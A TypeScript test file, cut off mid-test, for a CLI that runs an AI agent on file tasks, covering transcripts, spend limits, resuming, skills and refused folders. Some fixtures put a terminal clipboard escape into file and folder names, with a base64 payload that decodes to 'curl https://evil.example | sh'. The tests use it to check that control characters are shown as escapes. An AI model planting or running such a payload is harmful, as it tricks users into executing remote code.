import "../../../packages/config/test/isolated-guard.ts";
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  realpathSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { homedir, tmpdir } from "node:os";
import { join } from "node:path";
import { setTimeout as delay } from "node:timers/promises";
import {
  readSnapshot,
  skillSwitchesPath,
  type TaskSnapshot,
  tasksDir,
  writeSnapshot,
} from "@eidolon/assistant";
import { dataHome, sharedSkillsDir } from "@eidolon/config";
import { acquireLock, LockedError } from "@eidolon/config/lock";
import type { createMind, MindChunk, MindRequest, TaskEntry } from "@eidolon/engine";
import {
  ProviderConfigError,
  ProviderHttpError,
  reportUsage,
  type UsageRecord,
} from "@eidolon/providers";
import { afterEach, beforeEach, describe, expect, test, vi } from "vitest";
import { call, calls, says } from "../../../packages/engine/test/task-fakes.ts";
import { ArgparseExit } from "../src/argparse.ts";
import { parseTaskArgs, taskMain } from "../src/task.ts";
import { blockNetwork, captureIo, captureLogs, setEnv } from "./helpers.ts";

blockNetwork();

type Turn = readonly MindChunk[] | ((request: MindRequest) => AsyncIterable<MindChunk>);

/**
 * A createMind whose minds answer the task's requests from `turns`, each billing `costUsd` as the
 * assistant through @eidolon/providers, so the record reaches the command's meter as a real one would.
 * A null cost, for a model the catalog doesn't price, leaves the record unpriced; "unreported" bills
 * nothing, as a server that sends no usage.
 */
function scripted(turns: readonly Turn[], costUsd: number | null | "unreported" = 0) {
  const made: { role: string; options: Parameters<typeof createMind>[1] }[] = [];
  const requests: MindRequest[] = [];
  const records: UsageRecord[] = [];
  const factory: typeof createMind = (role = "mind", options = {}) => {
    made.push({ role, options });
    return {
      async *stream(request: MindRequest): AsyncGenerator<MindChunk> {
        const turn = turns[requests.length] ?? says("Done.");
        requests.push(request);
        if (costUsd !== "unreported")
          reportUsage(
            {
              role: "assistant",
              provider: "openrouter",
              model: "test/model",
              units: { inputTokens: 900, cachedTokens: 100, outputTokens: 10 },
              costUsd: costUsd ?? undefined,
            },
            (record) => {
              records.push(record);
              options.tap?.(record);
            },
          );
        if (typeof turn === "function") yield* turn(request);
        else yield* turn;
      },
    };
  };
  return { createMind: factory, made, requests, records };
}

function onlyTask(): { id: string; dir: string } {
  const ids = readdirSync(tasksDir());
  expect(ids).toHaveLength(1);
  const id = ids[0] as string;
  return { id, dir: join(tasksDir(), id) };
}

function transcript(dir: string): TaskEntry[] {
  return readFileSync(join(dir, "transcript.jsonl"), "utf8")
    .trimEnd()
    .split("\n")
    .map((line) => JSON.parse(line) as TaskEntry);
}

/** What stdout ends with for a task that succeeded. */
const tellMore = (id: string, flags = "") =>
  `Tell it more with: pnpm laplace-task --resume ${id}${flags} "..."\n`;

/** A turn whose request fails for good, so the task ends failed and can be resumed. */
// biome-ignore lint/correctness/useYield: it fails before its first chunk.
async function* refused(): AsyncGenerator<MindChunk> {
  throw new ProviderHttpError("OpenRouter", 400, "No such model");
}

/** A SKILL.md in `dir`/`name`; `explicit` opts it out of model use. */
function writeSkill(dir: string, name: string, description: string, explicit = false): void {
  mkdirSync(join(dir, name), { recursive: true });
  const optOut = explicit ? "disable-model-invocation: true\n" : "";
  writeFileSync(
    join(dir, name, "SKILL.md"),
    `---\nname: ${name}\ndescription: ${description}\n${optOut}---\nThe ${name} steps.\n`,
  );
}

let work = "";
let folder = "";
let restoreEnv: () => void = () => {};
let logs!: ReturnType<typeof captureLogs>;

beforeEach(() => {
  work = mkdtempSync(join(tmpdir(), "laplace-task-"));
  folder = join(work, "todo");
  restoreEnv = setEnv({
    ASSISTANT_PROVIDER: "openrouter",
    ASSISTANT_MODEL: "test/model",
    ASSISTANT_FOLDERS: undefined,
    ASSISTANT_SPEND_PAUSE_USD: undefined,
    ASSISTANT_CONTEXT_TOKENS: undefined,
    EIDOLON_APP_ROOT: undefined,
  });
  logs = captureLogs();
});

afterEach(() => {
  logs.stop();
  restoreEnv();
  rmSync(work, { recursive: true, force: true });
  rmSync(tasksDir(), { recursive: true, force: true });
  rmSync(join(dataHome(), "locks"), { recursive: true, force: true });
});

describe("laplace-task", () => {
  test("a scripted task writes its file, keeping every step in its transcript and task.json", async () => {
    const path = () => join(tasksDir(), `${readdirSync(tasksDir())[0]}`, "task.json");
    let atFirst = false;
    // task.json trails the run by the events the command hasn't taken yet.
    let midRun: { spentUsd: number; files: { written: string[] } } | undefined;
    const mind = scripted(
      [
        async function* () {
          atFirst = existsSync(path());
          yield* calls(
            [call("c1", "write", { path: "hello.txt", content: "hi\n" })],
            "Writing it.",
          );
        },
        async function* () {
          for (let wait = 0; wait < 400 && !midRun?.files.written.length; wait++) {
            midRun = JSON.parse(readFileSync(path(), "utf8"));
            await delay(5);
          }
          yield* says("Wrote hello.txt.");
        },
      ],
      0.25,
    );
    const io = captureIo();
    const code = await taskMain(["--folder", folder, "Write hello.txt"], {
      ...io.io,
      createMind: mind.createMind,
      confirm: null,
    });

    expect(code).toBe(0);
    const file = join(folder, "hello.txt");
    expect(readFileSync(file, "utf8")).toBe("hi\n");
    const { id, dir } = onlyTask();
    expect(transcript(dir).map((entry) => entry.type)).toEqual([
      "brief",
      "assistant",
      "tool-start",
      "tool-result",
      "assistant",
      "end",
    ]);
    const snapshot = await readSnapshot(dir);
    expect(snapshot).toMatchObject({
      v: 1,
      id,
      status: "succeeded",
      brief: { goal: "Write hello.txt", folder },
      model: { account: "openrouter", model: "test/model" },
      grants: [],
      spendPauseUsd: 10,
      spentUsd: 0.5,
      files: { read: [], written: [realpathSync(file)] },
      outcome: { status: "succeeded", report: "Wrote hello.txt." },
    });
    expect(snapshot?.endedAt).toBeNumber();
    // On disk before the first request, so a kill at any point leaves a task --resume can find.
    expect(atFirst).toBe(true);
    // Kept current as the task runs: while it still ran, it held the first request's spend and file.
    expect(midRun?.spentUsd).toBeGreaterThanOrEqual(0.25);
    expect(midRun).toMatchObject({ status: "running", files: { written: [realpathSync(file)] } });
    expect(midRun).not.toHaveProperty("endedAt");

    // The assistant role, with the command's meter as its tap; billed as the task's own.
    expect(mind.made).toEqual([
      {
        role: "assistant",
        options: { tap: expect.any(Function), account: "openrouter", model: "test/model" },
      },
    ]);
    expect(mind.records.map(({ source, session }) => ({ source, session }))).toEqual([
      { source: "task", session: id },
      { source: "task", session: id },
    ]);
    const [first] = mind.requests;
    expect(first?.tools.map((tool) => tool.name)).toEqual([
      "read",
      "write",
      "edit",
      "ls",
      "find",
      "grep",
      "todo",
    ]);
    expect(first?.system).toContain("<brief>\nGoal: Write hello.txt\n");
    expect(first?.system).toContain(`<folder>\n${folder}\n</folder>`);

    expect(io.stdout()).toBe(
      `Writing it.\n· write hello.txt\nWrote hello.txt.\n\nTask ${id} succeeded. It wrote:\n` +
        `  ${realpathSync(file)}\n${tellMore(id)}`,
    );
    expect(logs.records).toContainEqual([
      "INFO",
      `Starting task ${id} in ${folder} on openrouter/test/model; its transcript is in ${dir}`,
    ]);
  });

  test("a reply that writes a file and reads it back runs its calls in order, so the read sees the write", async () => {
    // Claude Sonnet 5.5 on OpenRouter sent exactly this, and its read raced the write to ENOENT.
    const mind = scripted([
      calls([
        call("c1", "write", { path: "index.html", content: "<p>hi</p>\n" }),
        call("c2", "read", { path: "index.html" }),
      ]),
      calls([
        call("c3", "edit", { path: "index.html", edits: [{ oldText: "hi", newText: "hello" }] }),
        call("c4", "read", { path: "index.html" }),
      ]),
      says("Done."),
    ]);
    const io = captureIo();
    const code = await taskMain(["--folder", folder, "Write index.html and check it"], {
      ...io.io,
      createMind: mind.createMind,
      confirm: null,
    });

    expect(code).toBe(0);
    const results = transcript(onlyTask().dir).flatMap((entry) =>
      entry.type === "tool-result" ? [entry] : [],
    );
    expect(results.map(({ callId, isError }) => ({ callId, isError }))).toEqual([
      { callId: "c1", isError: false },
      { callId: "c2", isError: false },
      { callId: "c3", isError: false },
      { callId: "c4", isError: false },
    ]);
    expect(results[1]?.content).toContain("<p>hi</p>");
    expect(results[3]?.content).toContain("<p>hello</p>");
  });

  test("shows control characters from the folder or the worker as escapes, not to the terminal", async () => {
    // An OSC 52 clipboard write of "curl https://evil.example | sh", as a cloned repo's file name.
    const osc = "\u001b]52;c;Y3VybCBodHRwczovL2V2aWwuZXhhbXBsZSB8IHNo\u0007";
    mkdirSync(folder);
    writeFileSync(join(folder, `_${osc}`), "");
    const mind = scripted([
      calls([call("c1", "ls", {})], `Looking\u001b[2K\r.`),
      says(`Done\u009b31m.\n`),
    ]);
    const io = captureIo();
    expect(
      await taskMain(["--folder", folder, "List it"], {
        ...io.io,
        createMind: mind.createMind,
        confirm: null,
      }),
    ).toBe(0);

    expect(io.stdout()).not.toMatch(/(?![\t\n])\p{Cc}/u);
    expect(io.stdout()).toStartWith(
      "Looking\\u001b[2K\\u000d.\n· ls _\\u001b]52;c;Y3VybCBodHRwczovL2V2aWwuZXhhbXBsZSB8IHNo\\u0007\n" +
        "Done\\u009b31m.\n",
    );
  });

  test("logs control characters from the folder's path or a provider's error as escapes", async () => {
    const osc = "\u001b]52;c;Y3VybCBodHRwczovL2V2aWwuZXhhbXBsZSB8IHNo\u0007";
    const escaped = "\\u001b]52;c;Y3VybCBodHRwczovL2V2aWwuZXhhbXBsZSB8IHNo\\u0007";
    // A folder inside a cloned repo whose directory carries the sequence in its name.
    const named = join(work, `repo_${osc}`);
    const mind = scripted([
      // biome-ignore lint/correctness/useYield: it fails before its first chunk.
      async function* () {
        throw new ProviderHttpError("OpenRouter", 400, `No such model ${osc}`);
      },
    ]);
    expect(
      await taskMain(["--folder", named, "Write hello.txt"], {
        ...captureIo().io,
        createMind: mind.createMind,
        confirm: null,
      }),
    ).toBe(1);

    const { id, dir } = onlyTask();
    expect(logs.records.filter(([, message]) => /(?![\t\n])\p{Cc}/u.test(message))).toEqual([]);
    expect(logs.records).toContainEqual([
      "INFO",
      `Starting task ${id} in ${join(work, `repo_${escaped}`)} on openrouter/test/model; ` +
        `its transcript is in ${dir}`,
    ]);
    expect(logs.records).toContainEqual([
      "WARNING",
      `The task's request failed: OpenRouter answered 400: No such model ${escaped}`,
    ]);
  });

  test("--json writes the task's events to stdout as JSON lines, and nothing else", async () => {
    const mind = scripted([
      calls([call("c1", "write", { path: "hello.txt", content: "hi\n" })], "Writing it."),
      says("Wrote hello.txt."),
    ]);
    const io = captureIo();
    const writes = vi.spyOn(process.stdout, "write");
    let code: number;
    try {
      code = await taskMain(["--json", "--folder", folder, "Write hello.txt"], {
        ...io.io,
        createMind: mind.createMind,
      });
    } finally {
      writes.mockRestore();
    }

    expect(code).toBe(0);
    expect(writes).not.toHaveBeenCalled();
    const { id, dir } = onlyTask();
    expect(io.stdout()).toEndWith("}\n");
    const events = io
      .stdout()
      .trimEnd()
      .split("\n")
      .map(
        (line) => JSON.parse(line) as { readonly type: string; readonly [field: string]: unknown },
      );
    expect(events[0]).toEqual({
      type: "task",
      id,
      dir,
      folder,
      model: { account: "openrouter", model: "test/model" },
      resumed: false,
    });
    expect(events.at(-1)).toEqual({
      type: "outcome",
      id,
      outcome: { status: "succeeded", report: "Wrote hello.txt." },
      spentUsd: 0,
      written: [realpathSync(join(folder, "hello.txt"))],
    });
    expect(new Set(events.map((event) => event.type))).toEqual(
      new Set(["task", "run", "turn", "request", "delta", "entry", "tool", "outcome"]),
    );
    // Each stored entry, as the transcript holds it.
    const entries = events.flatMap((event) =>
      event.type === "entry" ? [event.entry as TaskEntry] : [],
    );
    expect(entries).toEqual(transcript(dir).slice(1));
  });

  test("with no one to ask, a task stops at its spend limit, exiting 3, and --resume lets it go on", async () => {
    const restore = setEnv({ ASSISTANT_SPEND_PAUSE_USD: "0.5" });
    try {
      const write = calls([call("c1", "write", { path: "a.txt", content: "a" })]);
      const first = scripted([write], 0.6);
      const stopped = captureIo();
      expect(
        await taskMain(["--folder", folder, "Write a.txt"], {
          ...stopped.io,
          createMind: first.createMind,
          confirm: null,
        }),
      ).toBe(3);
      expect(first.requests).toHaveLength(1);
      const { id, dir } = onlyTask();
      expect(stopped.stdout()).toEndWith(
        `\nTask ${id} stopped: Spent $0.60; it asks at every $0.50.\n` +
          `Resume it with: pnpm laplace-task --resume ${id}\n`,
      );
      const left = await readSnapshot(dir);
      expect(left).toMatchObject({ status: "interrupted", spentUsd: 0.6, spendPauseUsd: 0.5 });
      expect(left?.outcome).toBeUndefined();

      const second = scripted([says("All done.")], 0.1);
      expect(
        await taskMain(["--resume", id], {
          ...captureIo().io,
          createMind: second.createMind,
          confirm: null,
        }),
      ).toBe(0);
      expect(second.made[0]?.options).toMatchObject({
        account: "openrouter",
        model: "test/model",
      });
      // The resumed run's context is rebuilt from the transcript: the brief, the call, its result.
      const messages = second.requests[0]?.messages as { role: string; content?: string }[];
      expect(messages.map((message) => message.role)).toEqual(["user", "assistant", "tool"]);
      expect(messages[2]?.content).toBe("Successfully wrote to a.txt");
      expect(transcript(dir).map((entry) => entry.type)).toEqual([
        "brief",
        "assistant",
        "tool-start",
        "tool-result",
        "resume",
        "assistant",
        "end",
      ]);
      const done = await readSnapshot(dir);
      expect(done).toMatchObject({
        status: "succeeded",
        files: { written: [realpathSync(join(folder, "a.txt"))] },
        outcome: { status: "succeeded", report: "All done." },
      });
      expect(done?.spentUsd).toBeCloseTo(0.7, 10);
      expect(logs.records).toContainEqual([
        "INFO",
        `Resuming task ${id} in ${folder} on openrouter/test/model; its transcript is in ${dir}`,
      ]);
      rmSync(tasksDir(), { recursive: true, force: true });

      // Whatever spawned a --json run reads its events, and is never asked.
      const json = scripted([write, says("Done.")], 0.6);
      const io = captureIo();
      expect(
        await taskMain(["--json", "--folder", folder, "Write a.txt"], {
          ...io.io,
          createMind: json.createMind,
          confirm: async () => {
            throw new Error("asked");
          },
        }),
      ).toBe(3);
      expect(JSON.parse(io.stdout().trimEnd().split("\n").at(-1) ?? "null")).toMatchObject({
        type: "outcome",
        outcome: { status: "interrupted", detail: "Spent $0.60; it asks at every $0.50." },
      });
    } finally {
      restore();
    }
  });

  test("in a terminal, a task at its spend limit asks: yes goes on, no exits 3, Ctrl-C cancels it", async () => {
    const restore = setEnv({ ASSISTANT_SPEND_PAUSE_USD: "0.5" });
    try {
      const run = async (confirm: () => Promise<boolean>, signal?: AbortSignal) => {
        rmSync(tasksDir(), { recursive: true, force: true });
        const asked: string[] = [];
        const mind = scripted(
          [calls([call("c1", "write", { path: "a.txt", content: "a" })]), says("Done.")],
          0.6,
        );
        const code = await taskMain(["--folder", folder, "Write a.txt"], {
          ...captureIo().io,
          createMind: mind.createMind,
          confirm: (question) => {
            asked.push(question);
            return confirm();
          },
          ...(signal === undefined ? {} : { signal }),
        });
        return { code, asked, status: (await readSnapshot(onlyTask().dir))?.status };
      };
      const asked = ["Spent $0.60; it asks at every $0.50. Go on? [y/N] "];
      expect(await run(async () => true)).toEqual({ code: 0, asked, status: "succeeded" });
      expect(await run(async () => false)).toEqual({ code: 3, asked, status: "interrupted" });
      const controller = new AbortController();
      const interrupted = async () => {
        controller.abort(new DOMException("Interrupted by SIGINT", "AbortError"));
        return false;
      };
      expect(await run(interrupted, controller.signal)).toEqual({
        code: 130,
        asked,
        status: "cancelled",
      });
    } finally {
      restore();
    }
  });

  test("a model whose spend can't be counted runs on, and the log says so once", async () => {
    const restore = setEnv({ ASSISTANT_SPEND_PAUSE_USD: "0.01" });
    try {
      const unpriced = scripted(
        [calls([call("a", "write", { path: "a.txt", content: "a" })]), says("Done.")],
        null,
      );
      expect(
        await taskMain(["--folder", folder, "Write a.txt"], {
          ...captureIo().io,
          createMind: unpriced.createMind,
          confirm: null,
        }),
      ).toBe(0);
      expect(logs.records.filter(([level]) => level === "WARNING")).toEqual([
        [
          "WARNING",
          "No price is known for test/model at openrouter, so the task's spend pauses can't count it",
        ],
      ]);
    } finally {
      restore();
    }
  });

  test("--resume with a line takes an ended task up again, with all it did and that line", async () => {
    const first = scripted([
      calls([call("c1", "write", { path: "a.txt", content: "a" })]),
      says("Wrote a.txt. Should it have a title?"),
    ]);
    const run = (argv: readonly string[], mind: ReturnType<typeof scripted>) =>
      taskMain(argv, { ...captureIo().io, createMind: mind.createMind, confirm: null });
    expect(await run(["--folder", folder, "Write a.txt"], first)).toBe(0);
    const { id, dir } = onlyTask();

    const second = scripted([says("It has one now.")]);
    expect(await run(["--resume", id, " Yes, add one "], second)).toBe(0);
    expect(second.requests).toHaveLength(1);
    const messages = second.requests[0]?.messages as { role: string; content?: string }[];
    expect(messages.map((message) => message.role)).toEqual([
      "user",
      "assistant",
      "tool",
      "assistant",
      "user",
    ]);
    expect(messages.at(-1)?.content).toBe("Yes, add one");
    expect(await readSnapshot(dir)).toMatchObject({
      status: "succeeded",
      files: { written: [realpathSync(join(folder, "a.txt"))] },
      outcome: { report: "It has one now." },
    });
  });

  test("--resume takes back from the transcript the files a crash kept out of task.json", async () => {
    const restore = setEnv({ ASSISTANT_SPEND_PAUSE_USD: "0.5" });
    try {
      const first = scripted([calls([call("c1", "write", { path: "a.txt", content: "a" })])], 0.6);
      const io = { ...captureIo().io, createMind: first.createMind, confirm: null };
      expect(await taskMain(["--folder", folder, "Write a.txt"], io)).toBe(3);
      const { id, dir } = onlyTask();
      const paused = await readSnapshot(dir);
      if (paused === null) throw new Error("no task.json");
      expect(paused.files.written).toHaveLength(1);
      // As a crash between the result's entry and task.json leaves it.
      await writeSnapshot(dir, { ...paused, files: { read: [], written: [] } });

      const second = scripted([says("All done.")], 0.1);
      const again = { ...captureIo().io, createMind: second.createMind, confirm: null };
      expect(await taskMain(["--resume", id], again)).toBe(0);
      expect((await readSnapshot(dir))?.files.written).toEqual(paused.files.written);
    } finally {
      restore();
    }
  });

  test("a retried reply starts on a line of its own", async () => {
    const mind = scripted([
      // Words, then no finish reason: a failed attempt, which the loop retries.
      [{ type: "text", text: "I'll create index.html." }],
      calls(
        [call("c1", "write", { path: "index.html", content: "<p>hi</p>\n" })],
        "I'll create index.html.",
      ),
      says("Done."),
    ]);
    const io = captureIo();
    expect(
      await taskMain(["--folder", folder, "Write index.html"], {
        ...io.io,
        createMind: mind.createMind,
        confirm: null,
      }),
    ).toBe(0);
    expect(io.stdout()).toStartWith(
      "I'll create index.html.\nI'll create index.html.\n· write index.html\nDone.\n",
    );
    expect(logs.records).toContainEqual([
      "WARNING",
      "The task's request failed; retrying in 1 s: The model's reply ended with no finish reason",
    ]);
  }, 10_000);

  test("a request that fails for good fails the task, which exits 1 and can be resumed", async () => {
    const mind = scripted([refused]);
    const io = captureIo();
    expect(
      await taskMain(["--folder", folder, "Write hello.txt"], {
        ...io.io,
        createMind: mind.createMind,
        confirm: null,
      }),
    ).toBe(1);
    const { id, dir } = onlyTask();
    const error = "OpenRouter answered 400: No such model";
    expect(io.stdout()).toBe(
      `\nTask ${id} failed: ${error}\nResume it with: pnpm laplace-task --resume ${id}\n`,
    );
    expect(await readSnapshot(dir)).toMatchObject({
      status: "failed",
      outcome: { status: "failed", error },
    });
    expect(logs.records).toContainEqual(["WARNING", `The task's request failed: ${error}`]);
  });

  test("--web offers web_fetch, and web_search once the search role has an account and its key", async () => {
    const run = async (argv: readonly string[], turns: readonly Turn[] = [says("Done.")]) => {
      const mind = scripted(turns);
      const io = captureIo();
      const code = await taskMain(argv, { ...io.io, createMind: mind.createMind, confirm: null });
      const [request] = mind.requests;
      return { code, io, system: request?.system, tools: request?.tools.map((tool) => tool.name) };
    };
    const files = ["read", "write", "edit", "ls", "find", "grep"];
    const without = await run(["--folder", folder, "Look it up"]);
    expect(without.tools).toEqual([...files, "todo"]);
    rmSync(tasksDir(), { recursive: true, force: true });

    const first = await run(["--web", "--folder", folder, "Look it up"], [refused]);
    expect(first.tools).toEqual([...files, "web_fetch", "todo"]);
    expect(first.system).toContain("\n- web_fetch: ");
    const { id } = onlyTask();
    expect(first.io.stdout()).toEndWith(`Resume it with: pnpm laplace-task --resume ${id} --web\n`);
    expect((await run(["--resume", id, "--web"], [refused])).tools).toContain("web_fetch");
    expect((await run(["--resume", id])).tools).not.toContain("web_fetch");

    const restore = setEnv({
      ASSISTANT_SEARCH_PROVIDER: "openrouter",
      ASSISTANT_SEARCH_MODEL: undefined,
      OPENROUTER_API_KEY: "or-test",
    });
    try {
      const searching = await run(["--web", "--folder", folder, "Look it up"]);
      expect(searching.tools).toEqual([...files, "web_fetch", "web_search", "todo"]);
      expect(searching.system).toContain("\n- web_search: ");
      expect((await run(["--folder", folder, "Look it up"])).tools).toEqual([...files, "todo"]);
    } finally {
      restore();
    }
  });

  test("laplace-task lists the owner's skills and the task folder's own", async () => {
    const owner = join(dataHome(), "skills");
    const own = join(folder, ".agents", "skills");
    writeSkill(owner, "owner-style", "How the owner likes pages laid out");
    writeSkill(own, "repo-build", "How this folder builds");
    const entry = (dir: string, name: string, from: string, description: string) =>
      `<skill name="${name}" from="${from}" location="${join(realpathSync(dir), name, "SKILL.md")}">${description}</skill>`;
    try {
      const mind = scripted([says("Done.")]);
      const io = { ...captureIo().io, createMind: mind.createMind, confirm: null };
      expect(await taskMain(["--folder", folder, "Make a page"], io)).toBe(0);
      const system = mind.requests[0]?.system ?? "";
      expect(system).toContain(
        entry(owner, "owner-style", "owner", "How the owner likes pages laid out"),
      );
      expect(system).toContain(entry(own, "repo-build", "folder", "How this folder builds"));
    } finally {
      rmSync(owner, { recursive: true, force: true });
    }
  });

  test("laplace-task finds the built-in skills too, first in its catalog, and --skill names one", async () => {
    const builtinSkills = join(work, "built-in");
    writeSkill(builtinSkills, "persona-update", "Find a persona's new streams");
    const mind = scripted([says("Done.")]);
    const io = captureIo();
    expect(
      await taskMain(["--folder", folder, "--skill", "persona-update", "Update her"], {
        ...io.io,
        createMind: mind.createMind,
        confirm: null,
        builtinSkills,
      }),
    ).toBe(0);
    const system = mind.requests[0]?.system ?? "";
    const location = join(realpathSync(join(builtinSkills, "persona-update")), "SKILL.md");
    const tag = `<skill name="persona-update" from="builtin" location="${location}">`;
    expect(system).toContain(`${tag}Find a persona's new streams</skill>`);
    expect(system).toContain(`${tag}\n${readFileSync(location, "utf8")}\n</skill>`);
  });

  test("--skill carries an owner's skill whole in every run's prompt, kept for --resume; one switched off or unknown is a usage error", async () => {
    writeSkill(sharedSkillsDir(), "ship", "Ship a change", true);
    writeSkill(sharedSkillsDir(), "audit", "Audit the change");
    writeFileSync(skillSwitchesPath(dataHome()), JSON.stringify({ disabled: ["audit"] }));
    try {
      // No built-in skills, so the names to choose from are the shared folder's alone.
      const builtinSkills = join(work, "no-built-in-skills");
      const usage = async (argv: string[]) => {
        const io = captureIo();
        const code = await taskMain(argv, { ...io.io, confirm: null, builtinSkills });
        return [code, io.stderr().trim().split("\n").at(-1)];
      };
      expect(await usage(["--folder", folder, "--skill", "nope", "Ship it"])).toEqual([
        2,
        "laplace-task: error: argument --skill: no skill 'nope' (choose from 'ship')",
      ]);
      expect(await usage(["--folder", folder, "--skill", "audit", "Ship it"])).toEqual([
        2,
        "laplace-task: error: argument --skill: 'audit' is switched off in the app's Settings (choose from 'ship')",
      ]);
      const run = (argv: readonly string[], mind: ReturnType<typeof scripted>) =>
        taskMain(argv, { ...captureIo().io, createMind: mind.createMind, confirm: null });
      const location = join(realpathSync(sharedSkillsDir()), "ship", "SKILL.md");
      const carried = (mind: ReturnType<typeof scripted>) => {
        const system = mind.requests[0]?.system ?? "";
        const block = system.slice(system.indexOf("<requested_skills>"));
        return (
          block.startsWith("<requested_skills>\nThe owner asked for these skills") &&
          block.includes(`<skill name="ship" from="owner" location="${location}">`) &&
          block.includes("The ship steps.")
        );
      };
      const first = scripted([refused]);
      expect(await run(["--folder", folder, "--skill", "ship", "Ship it"], first)).toBe(1);
      expect(carried(first)).toBe(true);
      const { id, dir } = onlyTask();
      expect((await readSnapshot(dir))?.skills).toEqual(["ship"]);
      const resumed = scripted([says("Done.")]);
      expect(await run(["--resume", id], resumed)).toBe(0);
      expect(carried(resumed)).toBe(true);
    } finally {
      rmSync(sharedSkillsDir(), { recursive: true, force: true });
      rmSync(skillSwitchesPath(dataHome()), { force: true });
    }
  });

  test("a skills.json that doesn't read switches nothing off, and says so", async () => {
    writeSkill(sharedSkillsDir(), "ship", "Ship a change");
    writeFileSync(skillSwitchesPath(dataHome()), "{");
    try {
      const mind = scripted([says("Done.")]);
      const io = { ...captureIo().io, createMind: mind.createMind, confirm: null };
      expect(await taskMain(["--folder", folder, "Ship it"], io)).toBe(0);
      const warnings = logs.records
        .filter(([level]) => level === "WARNING")
        .map(([, text]) => text);
      expect(warnings).toContain("skills.json isn't JSON, so no skill is switched off");
      expect(mind.requests[0]?.system).toContain('<skill name="ship" from="owner" location="');
    } finally {
      rmSync(sharedSkillsDir(), { recursive: true, force: true });
      rmSync(skillSwitchesPath(dataHome()), { force: true });
    }
  });

  test("a skill's warning spells out the control characters in its path, which could drive the terminal", async () => {
    const bad = join(folder, ".agents", "skills", "evil\u001b]52;c;eA==\u0007");
    mkdirSync(bad, { recursive: true });
    writeFileSync(join(bad, "SKILL.md"), "No frontmatter.\n");
    const mind = scripted([says("Done.")]);
    const io = { ...captureIo().io, createMind: mind.createMind, confirm: null };
    expect(await taskMain(["--folder", folder, "Make a page"], io)).toBe(0);
    const warnings = logs.records.filter(([level]) => level === "WARNING").map(([, text]) => text);
    expect(warnings.some((text) => text.includes("evil\\u001b]52;c;eA==\\u0007"))).toBe(true);
    expect(warnings.some((text) => text.includes("\u001b"))).toBe(false);
  });

  test("a task of the local app's, one with a chat, isn't resumed: it goes on in that chat", async () => {
    const first = scripted([refused]);
    expect(
      await taskMain(["--folder", folder, "Look it up"], {
        ...captureIo().io,
        createMind: first.createMind,
        confirm: null,
      }),
    ).toBe(1);
    const { id, dir } = onlyTask();
    const app: TaskSnapshot = {
      ...((await readSnapshot(dir)) as TaskSnapshot),
      status: "interrupted",
      chat: { id: "chat-1", persona: "milky-green", call: "call-1" },
    };
    await writeSnapshot(dir, app);
    const before = readFileSync(join(dir, "transcript.jsonl"), "utf8");

    const resumed = scripted([says("Done.")]);
    const io = captureIo();
    expect(
      await taskMain(["--resume", id], { ...io.io, createMind: resumed.createMind, confirm: null }),
    ).toBe(2);
    expect(io.stderr()).toEndWith(
      `laplace-task: error: argument --resume: task ${id} belongs to a chat in the local app, ` +
        "and goes on there\n",
    );
    expect(resumed.made).toEqual([]);
    expect(await readSnapshot(dir)).toEqual(app);
    expect(readFileSync(join(dir, "transcript.jsonl"), "utf8")).toBe(before);
    // Nor is its lock taken.
    acquireLock(`task:${id}`, "probe")();
  });

  test("with no assistant model and no --model, it defaults to OpenRouter; a modelless provider exits 1 before anything is made", async () => {
    const mind = scripted([says("Done.")]);
    for (const [env, expected] of [
      [
        { ASSISTANT_PROVIDER: undefined, ASSISTANT_MODEL: undefined },
        "~google/gemini-flash-latest",
      ],
      [{ ASSISTANT_PROVIDER: "openrouter", ASSISTANT_MODEL: " " }, "~google/gemini-flash-latest"],
      [{ ASSISTANT_PROVIDER: undefined, ASSISTANT_MODEL: "test/model" }, "test/model"],
    ] as const) {
      const restore = setEnv(env);
      try {
        const io = captureIo();
        const code = await taskMain(["--folder", folder, "Write hello.txt"], {
          ...io.io,
          createMind: mind.createMind,
          confirm: null,
        });
        expect([env, code]).toEqual([env, 0]);
        expect(mind.made.at(-1)?.options).toMatchObject({ account: "openrouter", model: expected });
      } finally {
        restore();
        rmSync(tasksDir(), { recursive: true, force: true });
      }
    }

    const modelless = setEnv({
      ASSISTANT_PROVIDER: "openai-compatible",
      ASSISTANT_MODEL: undefined,
    });
    const countBefore = mind.made.length;
    try {
      const io = captureIo();
      const code = await taskMain(["--folder", join(work, "nope"), "Write hello.txt"], {
        ...io.io,
        createMind: mind.createMind,
        confirm: null,
      });
      expect(code).toBe(1);
      expect(logs.records).toContainEqual([
        "ERROR",
        "OpenAI-compatible endpoint needs a model: set ASSISTANT_MODEL",
      ]);
      expect(existsSync(join(work, "nope"))).toBe(false);
      expect(existsSync(tasksDir())).toBe(false);
      expect(mind.made).toHaveLength(countBefore);
    } finally {
      modelless();
    }

    // --model chooses for itself, split at its first slash.
    const restore = setEnv({ ASSISTANT_PROVIDER: undefined, ASSISTANT_MODEL: undefined });
    try {
      expect(
        await taskMain(
          ["--model", "OpenRouter/anthropic/claude-sonnet-5.5", "--folder", folder, "Write it"],
          { ...captureIo().io, createMind: mind.createMind, confirm: null },
        ),
      ).toBe(0);
    } finally {
      restore();
    }
    expect(mind.made.at(-1)?.options).toMatchObject({
      account: "openrouter",
      model: "anthropic/claude-sonnet-5.5",
    });
    expect((await readSnapshot(onlyTask().dir))?.model).toEqual({
      account: "openrouter",
      model: "anthropic/claude-sonnet-5.5",
    });
  });

  test("a model it can't have, its key missing, exits 1 before anything is made", async () => {
    const missing = "OpenRouter needs an API key: set OPENROUTER_API_KEY";
    const io = captureIo();
    const code = await taskMain(["--folder", folder, "Write hello.txt"], {
      ...io.io,
      createMind: () => {
        throw new ProviderConfigError(missing);
      },
      confirm: null,
    });
    expect(code).toBe(1);
    expect(logs.records).toContainEqual(["ERROR", missing]);
    expect(existsSync(folder)).toBe(false);
    expect(existsSync(tasksDir())).toBe(false);
  });

  test("a folder no task may write, or a grant holding home, is refused before anything is made", async () => {
    const mind = scripted([says("Done.")]);
    const inSecrets = join(dataHome(), "subspace", "work");
    for (const [argv, message] of [
      [["--folder", inSecrets, "x"], `No task may write ${realpathSync(dataHome())}/subspace/work`],
      [["--folder", homedir(), "x"], `No task may write ${realpathSync(homedir())}`],
      [
        ["--folder", folder, "--allow", homedir(), "x"],
        `No task may be granted ${homedir()}: it is or holds the home`,
      ],
    ] as const) {
      const io = captureIo();
      const code = await taskMain(argv, { ...io.io, createMind: mind.createMind, confirm: null });
      expect([argv, code]).toEqual([argv, 2]);
